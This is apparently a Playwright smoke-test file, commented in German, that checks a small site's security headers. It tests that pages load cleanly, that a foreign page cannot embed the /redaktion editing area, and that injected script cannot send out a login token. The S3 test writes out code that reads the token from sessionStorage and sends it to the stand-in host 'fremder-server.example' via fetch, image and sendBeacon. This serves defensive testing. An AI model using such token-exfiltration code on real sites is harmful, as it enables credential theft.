// Rauchtests zu den Sicherheitsangaben der Seite (SPT-02, Issue #50, Kommentar „Szenarien (07.12.2026)“) mit WebKit in
// iPhone-Größe. Die Testseite schickt dieselben Angaben wie das Programm bei Cloudflare (tests/support/test-site.ts).
import { expect, test, type Page } from '@playwright/test';
import { createServer } from 'node:http';
import type { AddressInfo } from 'node:net';
import { createFakeGitHub } from '../support/fake-github.ts';
import { card, openAs, repoFiles, save, savedFiles, textField } from '../support/redaktion-page.ts';

/** Merkt sich alles, was der Browser wegen der Sicherheitsangaben verweigert (vor dem ersten Skript der Seite). */
async function recordBlocked(page: Page) {
  await page.addInitScript(() => {
    const blocked: string[] = [];
    (window as unknown as { blocked: string[] }).blocked = blocked;
    document.addEventListener('securitypolicyviolation', (event) => blocked.push(`${event.effectiveDirective} ${event.blockedURI}`));
  });
  return () => page.evaluate(() => (window as unknown as { blocked: string[] }).blocked);
}

/** Zählt Anfragen an andere Server als die Testseite. */
function recordForeign(page: Page, baseURL: string | undefined) {
  const foreign: string[] = [];
  page.on('request', (request) => {
    const url = new URL(request.url());
    if (url.origin !== new URL(baseURL ?? '').origin && url.protocol !== 'data:') foreign.push(request.url());
  });
  return foreign;
}

test.describe('S1: alles funktioniert wie vorher', () => {
  // Dazu die Anmeldung zur Fahrt mit ihrem Formular und ihren Ergebnisseiten (unabhängige Prüfung, Befund 1).
  const pages = ['/', '/impressum', '/datenschutz', '/redaktion', '/anmeldung', '/anmeldung/fast-geschafft', '/anmeldung/danke', '/anmeldung/abgelaufen', '/anmeldung/fehler', '/anmeldung/zu-viele', '/anmeldung/bestaetigen'];
  for (const path of pages) {
    test(`${path} schickt die Sicherheitsangaben, und der Browser verweigert nichts`, async ({ page, baseURL }) => {
      const blocked = await recordBlocked(page);
      const foreign = recordForeign(page, baseURL);
      const response = await page.goto(path, { waitUntil: 'networkidle' });
      const headers = response?.headers() ?? {};
      expect(headers['content-security-policy']).toContain("frame-ancestors 'none'");
      expect(headers['referrer-policy']).toBe('same-origin');
      // #145, S1: Die Seite funktioniert auch, wenn der Browser keinen Dateityp mehr raten darf.
      expect(headers['x-content-type-options']).toBe('nosniff');
      expect(headers['strict-transport-security']).toBe('max-age=31536000');
      await expect(page.getByRole('heading', { level: 1 })).toBeVisible();
      // Stile und Schriften kommen an: Die Überschrift hat die Schrift aus dem Stil der Seite, und keine Schrift scheitert.
      expect(await page.getByRole('heading', { level: 1 }).evaluate((h1) => getComputedStyle(h1).fontFamily)).toContain('Playfair');
      const fonts = await page.evaluate(async () => {
        await document.fonts.ready;
        return [...document.fonts].map((font) => font.status).filter((status) => status !== 'unloaded');
      });
      expect(fonts.length).toBeGreaterThan(0);
      expect(fonts.every((status) => status === 'loaded')).toBe(true);
      expect(await blocked()).toEqual([]);
      expect(foreign).toEqual([]);
    });
  }

  test('der Link zu Pisten-Bingo steht auf der Startseite wie vorher', async ({ page }) => {
    await page.goto('/');
    await expect(page.locator('[aria-labelledby="bingo"]').getByRole('link', { name: 'Zum Testspiel' })).toHaveAttribute('href', 'https://example.org/testspiel');
  });

  test('Anna lädt und speichert in /redaktion wie vorher, ohne dass der Browser etwas verweigert', async ({ page, baseURL }) => {
    const blocked = await recordBlocked(page);
    const foreign = recordForeign(page, baseURL);
    const fake = createFakeGitHub(repoFiles());
    await openAs(page, fake, 'token-anna');
    await textField(card(page, 0)).fill('Neuer erfundener Text.');
    await save(page);
    await expect(page.getByRole('status')).toContainText('Gespeichert');
    expect(Object.values(savedFiles(fake)).join('\n')).toContain('Neuer erfundener Text.');
    expect(await blocked()).toEqual([]);
    expect(foreign).toEqual([]);
  });
});

/**
 * Öffnet eine fremde Seite, die nur /redaktion als Rahmen enthält, und wartet, bis /redaktion dort angezeigt wäre.
 * Die fremde Seite kommt von einem echten zweiten Server auf dem Rechner (anderer Port, also eine andere Herkunft):
 * Eine nur vorgetäuschte Antwort hält Chromium für eine Seite aus dem Internet und sperrt ihr jeden Zugriff auf den
 * eigenen Rechner, auch ohne unsere Sicherheitsangaben (#160). Ohne Verschlüsselung wie die Testseite, sonst
 * blockiert der Browser den Rahmen schon deshalb.
 */
async function embedRedaktion(page: Page, baseURL: string | undefined) {
  const target = `${baseURL}/redaktion`;
  const failures: (string | undefined)[] = [];
  page.on('requestfailed', (request) => {
    if (request.url() === target) failures.push(request.failure()?.errorText);
  });
  const foreignSite = createServer((_request, response) => {
    response.setHeader('content-type', 'text/html');
    response.end(`<!doctype html><iframe src="${target}" width="390" height="600"></iframe>`);
  });
  await new Promise<void>((ready) => foreignSite.listen(0, '127.0.0.1', ready));
  try {
    const answer = page.waitForResponse(target);
    await page.goto(`http://127.0.0.1:${(foreignSite.address() as AddressInfo).port}/`);
    expect((await answer).status()).toBe(200);
    await page.waitForTimeout(1000);
  } finally {
    foreignSite.close();
    foreignSite.closeAllConnections();
  }
  const frame = page.frames().find((candidate) => candidate !== page.mainFrame());
  expect(frame).toBeDefined();
  return { url: () => frame?.url(), text: () => frame?.evaluate(() => document.body?.innerText ?? ''), failures };
}

test('S2: Eine fremde Seite bettet /redaktion ein, der Browser zeigt dort nichts an', async ({ page, baseURL, browserName }) => {
  const shown = await embedRedaktion(page, baseURL);
  if (browserName === 'chromium') {
    // Chromium zeigt statt eines leeren Rahmens seine eigene Fehlerseite und nennt als Grund die Antwort von /redaktion.
    expect(shown.url()).toBe('chrome-error://chromewebdata/');
    expect(shown.failures).toEqual(['net::ERR_BLOCKED_BY_RESPONSE']);
  } else {
    expect(shown.url()).toBe(`${baseURL}/redaktion`);
    expect(await shown.text()).toBe('');
  }
});

test('S2, Gegenprobe: Ohne das Verbot in den Sicherheitsangaben wäre /redaktion auf der fremden Seite zu sehen', async ({ page, baseURL }) => {
  // Belegt in jedem Browser, dass S2 ohne das Verbot rot würde. Ob der Rahmen aus einem anderen Grund gesperrt ist,
  // erkennt S2 selbst: an der Antwort 200 und in Chromium am genannten Grund.
  await page.route(`${baseURL}/redaktion`, async (route) => {
    const response = await route.fetch();
    const headers = response.headers();
    const policy = headers['content-security-policy'] ?? '';
    await route.fulfill({ response, headers: { ...headers, 'content-security-policy': policy.replace("frame-ancestors 'none'", '') } });
  });
  const shown = await embedRedaktion(page, baseURL);
  await expect.poll(shown.url).toBe(`${baseURL}/redaktion`);
  await expect.poll(shown.text).toContain('Bearbeitungsbereich');
});

test('S3: Eingeschleuster Code will den Zugang an einen fremden Server schicken, der Browser blockiert die Verbindung', async ({ page }) => {
  // Kommt eine Anfrage doch durch, antwortet hier der „fremde Server“, damit der Test sie sieht statt ins Netz zu gehen.
  const arrived: string[] = [];
  await page.route('https://fremder-server.example/**', (route) => {
    arrived.push(route.request().url());
    return route.fulfill({ status: 200, body: 'angekommen' });
  });
  const blocked = await recordBlocked(page);
  const fake = createFakeGitHub(repoFiles());
  await openAs(page, fake, 'token-anna');
  await expect(textField(card(page, 0))).toBeVisible();
  const result = await page.evaluate(async () => {
    const token = sessionStorage.getItem('redaktion-token') ?? '';
    const viaFetch = await fetch(`https://fremder-server.example/fetch?z=${token}`, { method: 'POST', body: token, mode: 'no-cors' }).then(
      () => 'durchgekommen',
      () => 'blockiert',
    );
    const image = new Image();
    image.src = `https://fremder-server.example/bild?z=${token}`;
    const viaImage = await image.decode().then(
      () => 'durchgekommen',
      () => 'blockiert',
    );
    navigator.sendBeacon(`https://fremder-server.example/beacon?z=${token}`, token);
    return { token, viaFetch, viaImage };
  });
  expect(result.token).toBe('token-anna');
  expect(result.viaFetch).toBe('blockiert');
  expect(result.viaImage).toBe('blockiert');
  await page.waitForTimeout(500);
  expect(arrived).toEqual([]);
  expect((await blocked()).map((entry) => entry.split(' ')[0]).sort()).toEqual(['connect-src', 'connect-src', 'img-src']);
});
